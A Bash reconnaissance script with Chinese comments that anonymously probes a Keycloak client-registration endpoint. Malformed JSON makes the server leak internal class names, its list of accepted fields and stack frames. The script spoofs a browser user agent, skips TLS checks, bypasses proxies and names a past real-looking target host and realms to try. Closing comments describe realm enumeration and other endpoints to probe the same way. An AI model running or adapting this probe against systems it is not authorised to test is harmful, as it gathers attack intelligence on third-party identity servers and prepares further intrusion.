#!/usr/bin/env bash
# Keycloak 动态客户端注册端点：匿名 JSON 反序列化先于 Trusted Hosts 策略
# → 400 错误体回显内部类全限定名 + 54 个可接受字段 + Quarkus/RESTEasy 运行时栈帧
#
# 价值：确认实现栈（Keycloak Quarkus 发行版）、判定版本族、拿到
#       OIDCClientRepresentation 的完整字段闭包（后续参数推断的词表），
#       并证明「策略判定晚于请求体解析」这一门序缺陷。
# 边界：合法字段体最终仍被 Trusted Hosts 策略 403 拒绝 —— 没有注册绕过，只算信息泄露（low）。
#
# 前置条件
#   * 目标为 Keycloak（Quarkus 发行版；legacy 部署在 /auth 前缀下，26+ 默认无 /auth）
#   * 目标 realm 的 client-registration 端点对外可达（未 404）
#   * 零凭据 / 零 Cookie / 零 Token
#   * 必须直连：curl --noproxy '*'（平台 mitm 代理会改写错误体，这是最常见的假阴性来源）
#   * 串行探测，>=1s/请求；只读，不要刷
#
# 用法：
#   H=https://client.<domain> R=BackOffice bash keycloak_dcr_anon_error_leak.sh
#   H=https://<kc> R=master        bash keycloak_dcr_anon_error_leak.sh   # 同族多 realm 对照

set -u
H=${H:-https://client.<domain>}      # Keycloak 主机（历史实例：client.vaultmoney.io）
R=${R:-BackOffice}                   # realm：master / BackOffice / FrontOffice / <tenant>
P="/auth/realms/${R}/clients-registrations/openid-connect"
# 新版 Keycloak（无 /auth 前缀）改用：
# P="/realms/${R}/clients-registrations/openid-connect"

UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
CURL=(curl -sS --noproxy '*' -k -m 20
      -H "User-Agent: $UA"
      -H 'Content-Type: application/json')
URL="$H$P"

echo "== target: $URL"

# ---------------------------------------------------------------
# [1] 主判据：OIDC 表示法里不存在 clientId（DCR 用 client_name / redirect_uris）
#     期望 400，响应体形如：
#     {"error":"Unrecognized field \"clientId\" (class org.keycloak.representations.oidc.OIDCClientRepresentation),
#      not marked as ignorable (54 known properties: \"tos_uri\", \"redirect_uris\", ...)
#       at [Source: (io.quarkus.vertx.http.runtime.VertxInputStream); line: 1, column: 14]
#       (through reference chain: org.keycloak.representations.oidc.OIDCClientRepresentation[\"clientId\"])"}
# ---------------------------------------------------------------
echo
echo "== [1] 未知字段体（主判据）"
BODY1=$("${CURL[@]}" -w '\n#HTTP:%{http_code} #SIZE:%{size_download}' \
        -X POST --data-binary '{"clientId":"zzzz_probe_nonexistent_9910"}' "$URL")
CODE1=$(printf '%s' "$BODY1" | tail -1)
echo "  $CODE1"
printf '%s' "$BODY1" | sed '$d'

printf '%s' "$BODY1" | grep -q 'Unrecognized field' \
  && printf '%s' "$BODY1" | grep -q 'org\.keycloak\.representations\.oidc\.OIDCClientRepresentation' \
  && printf '%s' "$BODY1" | grep -qE '\([0-9]+ known properties' \
  && echo "  >>> HIT: 内部类名 + 字段闭包回显（信息泄露成立）" \
  || echo "  >>> MISS: 见文末『常见失败原因』"

# 字段清单提取（54 个可接受字段 → 后续客户端参数词表）
printf '%s' "$BODY1" | grep -oE '"[a-z_]+"' | sort -u | tr '\n' ' '; echo

sleep 1

# ---------------------------------------------------------------
# [2] 对照 A：空对象 {} —— 期望 403 insufficient_scope / Trusted Hosts
#     证明策略校验发生在反序列化之后（门序缺陷），且匿名注册确实被拦
# ---------------------------------------------------------------
echo
echo "== [2] 对照：空对象（期望 403 Trusted Hosts）"
"${CURL[@]}" -w '\n  #HTTP:%{http_code} #SIZE:%{size_download}\n' \
  -X POST --data-binary '{}' "$URL"

sleep 1

# ---------------------------------------------------------------
# [3] 对照 B：合法字段体 —— 反序列化能过，仍应 403 Trusted Hosts
#     若这里 200/201，说明该 realm 允许匿名 DCR（另一类问题，另立条目）
# ---------------------------------------------------------------
echo
echo "== [3] 对照：合法 OIDC 字段体（期望 403 Trusted Hosts）"
"${CURL[@]}" -w '\n  #HTTP:%{http_code} #SIZE:%{size_download}\n' \
  -X POST --data-binary '{"client_name":"zzzprobe9910","redirect_uris":["https://example.invalid/cb"]}' "$URL"

# 判读
#   [1]=400 含 Unrecognized field + OIDCClientRepresentation + (N known properties)
#   且 [2]/[3]=403 Policy 'Trusted Hosts' rejected ... Host not trusted
#   → 信息泄露成立（low）：内部实现栈/版本族/字段闭包外泄，但注册被拦。
#
# 常见失败原因
#   * 走代理：响应被压缩/替换 → 永远看不到 400 原文。必须 --noproxy '*'。
#   * 漏 Content-Type: application/json → 415，不进 JSON 反序列化分支。
#   * realm 名错 → 404 {"error":"Realm does not exist"}（可当 realm 枚举 oracle）。
#   * 该 realm 关闭了 client-registration → 404 空体。
#   * 策略前置版本/配置：主判据也直接 403 Trusted Hosts，则此点无可利用的回显分支。
#   * 大流量并发会被 ingress/CDN 限速，串行 >=1s 即可。
#
# 同族扩展（同一门序思路，换端点即可）
#   * /auth/realms/<realm>/clients-registrations/default（老式 default 表示法）
#   * /auth/realms/<realm>/clients-registrations/saml2-entity-descriptor
#   任何在鉴权/策略前做 DTO 绑定的写面，都可用「未知字段」或「类型错配」取类名与字段闭包；
#   只有回显带包名（如 org.keycloak.*）时才可用于确认产品/版本族，避免把普通校验文案当泄露。